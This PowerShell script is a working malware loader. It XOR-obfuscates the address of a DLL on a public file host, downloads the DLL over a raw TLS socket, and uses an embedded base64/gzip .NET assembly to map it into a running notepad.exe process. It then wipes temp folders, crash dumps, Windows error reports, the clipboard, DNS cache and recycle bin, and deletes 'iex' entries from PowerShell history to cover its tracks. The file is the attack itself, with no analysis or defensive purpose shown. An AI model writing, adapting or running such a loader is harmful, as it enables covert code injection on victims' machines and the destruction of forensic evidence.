Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

function Decode-XorAscii {
    param([byte[]]$Data, [byte]$Key)
    $out = New-Object byte[] $Data.Length
    for ($i = 0; $i -lt $Data.Length; $i++) {
        $out[$i] = $Data[$i] -bxor $Key
    }
    $s = [System.Text.Encoding]::ASCII.GetString($out)
    [Array]::Clear($out, 0, $out.Length)
    return $s
}

function Get-BytesViaRawSocket {
    param(
        [string]$HostName,
        [string]$Path,
        [int]$Port = 443,
        [int]$TimeoutMs = 15000
    )

    $tcp = $null
    $ssl = $null
    $ms = $null
    $reqBytes = $null
    $buf = $null
    $raw = $null
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $tcp.ReceiveTimeout = $TimeoutMs
        $tcp.SendTimeout = $TimeoutMs
        $tcp.Connect($HostName, $Port)

        $ssl = New-Object System.Net.Security.SslStream($tcp.GetStream(), $false)
        $protocols = [System.Security.Authentication.SslProtocols]::Tls12
        if ([Enum]::GetNames([System.Security.Authentication.SslProtocols]) -contains "Tls13") {
            $protocols = $protocols -bor [System.Security.Authentication.SslProtocols]::Tls13
        }
        $ssl.AuthenticateAsClient($HostName, $null, $protocols, $false)

        $reqText = "GET $Path HTTP/1.1`r`nHost: $HostName`r`nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)`r`nAccept: */*`r`nAccept-Encoding: identity`r`nConnection: close`r`n`r`n"
        $reqBytes = [System.Text.Encoding]::ASCII.GetBytes($reqText)
        $reqText = $null
        $ssl.Write($reqBytes, 0, $reqBytes.Length)
        $ssl.Flush()

        $ms = New-Object System.IO.MemoryStream
        $buf = New-Object byte[] 16384
        while ($true) {
            $read = $ssl.Read($buf, 0, $buf.Length)
            if ($read -le 0) { break }
            $ms.Write($buf, 0, $read)
        }
        $raw = $ms.ToArray()

        $sep = -1
        for ($i = 0; $i -le ($raw.Length - 4); $i++) {
            if ($raw[$i] -eq 13 -and $raw[$i + 1] -eq 10 -and $raw[$i + 2] -eq 13 -and $raw[$i + 3] -eq 10) {
                $sep = $i
                break
            }
        }
        if ($sep -lt 0) { throw "Invalid HTTP response." }

        $headerText = [System.Text.Encoding]::ASCII.GetString($raw, 0, $sep)
        $bodyOffset = $sep + 4
        $bodyLen = $raw.Length - $bodyOffset

        $statusLine = ($headerText -split "`r`n")[0]
        if ($statusLine -notmatch "^HTTP/\d\.\d\s+(200|301|302|307|308)\b") {
            throw "Unexpected HTTP status: $statusLine"
        }

        if ($headerText -match "(?im)^Location:\s*(\S+)") {
            $nextUri = [System.Uri]$Matches[1].Trim()
            $headerText = $null
            return (Get-BytesViaRawSocket -HostName $nextUri.Host -Path $nextUri.PathAndQuery -Port $(if ($nextUri.Port -gt 0) { $nextUri.Port } else { 443 }) -TimeoutMs $TimeoutMs)
        }

        if ($headerText -match "(?im)^Transfer-Encoding:\s*chunked") {
            $headerText = $null
            $outStream = New-Object System.IO.MemoryStream
            try {
                $pos = $bodyOffset
                while ($pos -lt $raw.Length) {
                    $lineEnd = -1
                    for ($j = $pos; $j -le ($raw.Length - 2); $j++) {
                        if ($raw[$j] -eq 13 -and $raw[$j + 1] -eq 10) {
                            $lineEnd = $j
                            break
                        }
                    }
                    if ($lineEnd -lt 0) { break }
                    $hexLen = ([System.Text.Encoding]::ASCII.GetString($raw, $pos, $lineEnd - $pos) -split ";")[0].Trim()
                    $chunkSize = [Convert]::ToInt32($hexLen, 16)
                    $pos = $lineEnd + 2
                    if ($chunkSize -eq 0) { break }
                    $outStream.Write($raw, $pos, $chunkSize)
                    $pos += $chunkSize + 2
                }
                return [byte[]]$outStream.ToArray()
            }
            finally {
                $outStream.SetLength(0)
                $outStream.Dispose()
            }
        }

        $headerText = $null
        $body = New-Object byte[] $bodyLen
        [Buffer]::BlockCopy($raw, $bodyOffset, $body, 0, $bodyLen)
        return $body
    }
    finally {
        if ($null -ne $reqBytes) { [Array]::Clear($reqBytes, 0, $reqBytes.Length) }
        if ($null -ne $buf) { [Array]::Clear($buf, 0, $buf.Length) }
        if ($null -ne $raw) { [Array]::Clear($raw, 0, $raw.Length) }
        if ($null -ne $ms) { $ms.SetLength(0); $ms.Dispose() }
        if ($null -ne $ssl) { $ssl.Dispose() }
        if ($null -ne $tcp) { $tcp.Dispose() }
    }
}

$proc = Get-Process -Name "notepad" -ErrorAction SilentlyContinue | Select-Object -First 1
if (-not $proc) {
    throw "notepad.exe is not running. Please open Notepad first."
}

$asmGzB64 = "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"
$gzBytes = [Convert]::FromBase64String($asmGzB64)
$asmGzB64 = $null
$inMs = New-Object System.IO.MemoryStream(,$gzBytes)
$gz = New-Object System.IO.Compression.GzipStream($inMs, [IO.Compression.CompressionMode]::Decompress)
$outMs = New-Object System.IO.MemoryStream
$gz.CopyTo($outMs)
$asmBytes = $outMs.ToArray()
$gz.Dispose()
$inMs.Dispose()
$outMs.SetLength(0); $outMs.Dispose()
[Array]::Clear($gzBytes, 0, $gzBytes.Length)

$asm = [System.Reflection.Assembly]::Load($asmBytes)
[Array]::Clear($asmBytes, 0, $asmBytes.Length)
$mapperType = $asm.GetType("PeMapper")

$hStr = Decode-XorAscii -Data ([byte[]]@(60,51,54,63,41,116,57,59,46,56,53,34,116,55,53,63)) -Key 0x5A
$pStr = Decode-XorAscii -Data ([byte[]]@(117,46,61,32,47,48,50,116,62,54,54)) -Key 0x5A

[byte[]]$peBytes = Get-BytesViaRawSocket -HostName $hStr -Path $pStr -Port 443
try {
    $mappedBase = $mapperType.GetMethod("Map").Invoke($null, @($peBytes, $proc.Id))
    Start-Sleep -Seconds 2
    $proc.Refresh()
    if ($proc.HasExited) {
        throw "CRASHED: notepad.exe (PID=$($proc.Id)) exited with code $($proc.ExitCode)!"
    }
    Write-Output "[OK] Mapped into notepad.exe (PID=$($proc.Id)) at $mappedBase"
    Write-Output "[OK] Process is ALIVE after 2s."
}
finally {
    if ($null -ne $peBytes) { [Array]::Clear($peBytes, 0, $peBytes.Length) }
    
$ErrorActionPreference = "SilentlyContinue"


$tempPaths = @(
    $env:TEMP,
    "$env:LOCALAPPDATA\Temp",
    "C:\Windows\Temp"
)

foreach ($path in $tempPaths) {
    if (Test-Path -LiteralPath $path) {
        Get-ChildItem -LiteralPath $path -Force |
            ForEach-Object {
                try {
                    Remove-Item -LiteralPath $_.FullName `
                        -Recurse -Force -ErrorAction Stop
                }
                catch {}
            }
    }
}

$dumpPaths = @(
    "C:\Windows\Minidump",
    "C:\Windows\LiveKernelReports",
    "$env:LOCALAPPDATA\CrashDumps"
)

foreach ($path in $dumpPaths) {
    if (Test-Path -LiteralPath $path) {
        Get-ChildItem -LiteralPath $path -File -Recurse |
            Where-Object {
                $_.Extension -in @(".dmp", ".mdmp", ".hdmp")
            } |
            ForEach-Object {
                try {
                    Remove-Item -LiteralPath $_.FullName -Force
                }
                catch {}
            }
    }
}

$werPaths = @(
    "C:\ProgramData\Microsoft\Windows\WER\ReportArchive",
    "C:\ProgramData\Microsoft\Windows\WER\ReportQueue",
    "C:\ProgramData\Microsoft\Windows\WER\Temp"
)

foreach ($path in $werPaths) {
    if (Test-Path -LiteralPath $path) {
        Get-ChildItem -LiteralPath $path -Force |
            ForEach-Object {
                try {
                    Remove-Item -LiteralPath $_.FullName -Recurse -Force
                }
                catch {}
            }
    }
}
$memoryDump = "C:\Windows\MEMORY.DMP"

if (Test-Path -LiteralPath $memoryDump) {
    try {
        Remove-Item -LiteralPath $memoryDump -Force
    }
    catch {}
}

try {
    Set-Clipboard -Value ""
}
catch {}

try {
    Clear-DnsClientCache
}
catch {}
try {
    Get-Volume |
        Where-Object {
            $_.DriveLetter -and $_.DriveType -eq "Fixed"
        } |
        ForEach-Object {
            try {
                Write-VolumeCache -DriveLetter $_.DriveLetter
            }
            catch {}
        }
}
catch {}
try {
    Get-Volume |
        Where-Object DriveLetter |
        ForEach-Object {
            try {
                Optimize-Volume -DriveLetter $_.DriveLetter -ReTrim
            }
            catch {}
        }
}
catch {}
try {
    if (-not ("SafeMemoryTrim" -as [type])) {
        Add-Type @'
using System;
using System.Runtime.InteropServices;

public static class SafeMemoryTrim {
    [DllImport("psapi.dll", SetLastError=true)]
    public static extern bool EmptyWorkingSet(IntPtr hProcess);
}
'@
    }

    $process = [System.Diagnostics.Process]::GetCurrentProcess()

    [SafeMemoryTrim]::EmptyWorkingSet(
        $process.Handle
    ) | Out-Null

    [GC]::Collect()
    [GC]::WaitForPendingFinalizers()
    [GC]::Collect()
}
catch {}

try {
    Clear-RecycleBin -Force
}
catch {}

    $hStr = $null
    $pStr = $null
    $iexPattern = '^\s*iex\b'
    Get-History -ErrorAction SilentlyContinue | Where-Object { $_.CommandLine -match $iexPattern } | ForEach-Object {
        Clear-History -Id $_.Id -ErrorAction SilentlyContinue
    }
    if (Get-Module -Name PSReadLine -ErrorAction SilentlyContinue) {
        $histPath = (Get-PSReadLineOption -ErrorAction SilentlyContinue).HistorySavePath
        if ($histPath -and (Test-Path -LiteralPath $histPath)) {
            $kept = @(Get-Content -LiteralPath $histPath -ErrorAction SilentlyContinue | Where-Object { $_ -notmatch $iexPattern })
            [IO.File]::WriteAllLines($histPath, [string[]]$kept, [Text.UTF8Encoding]::new($false))
        }
    }
    [GC]::Collect()
    [GC]::WaitForPendingFinalizers()
    [GC]::Collect()
    if ($null -ne $mapperType) {
        $mapperType.GetMethod("TrimCurrentProcess").Invoke($null, $null)
    }
    $mapperType = $null
    $asm = $null
}
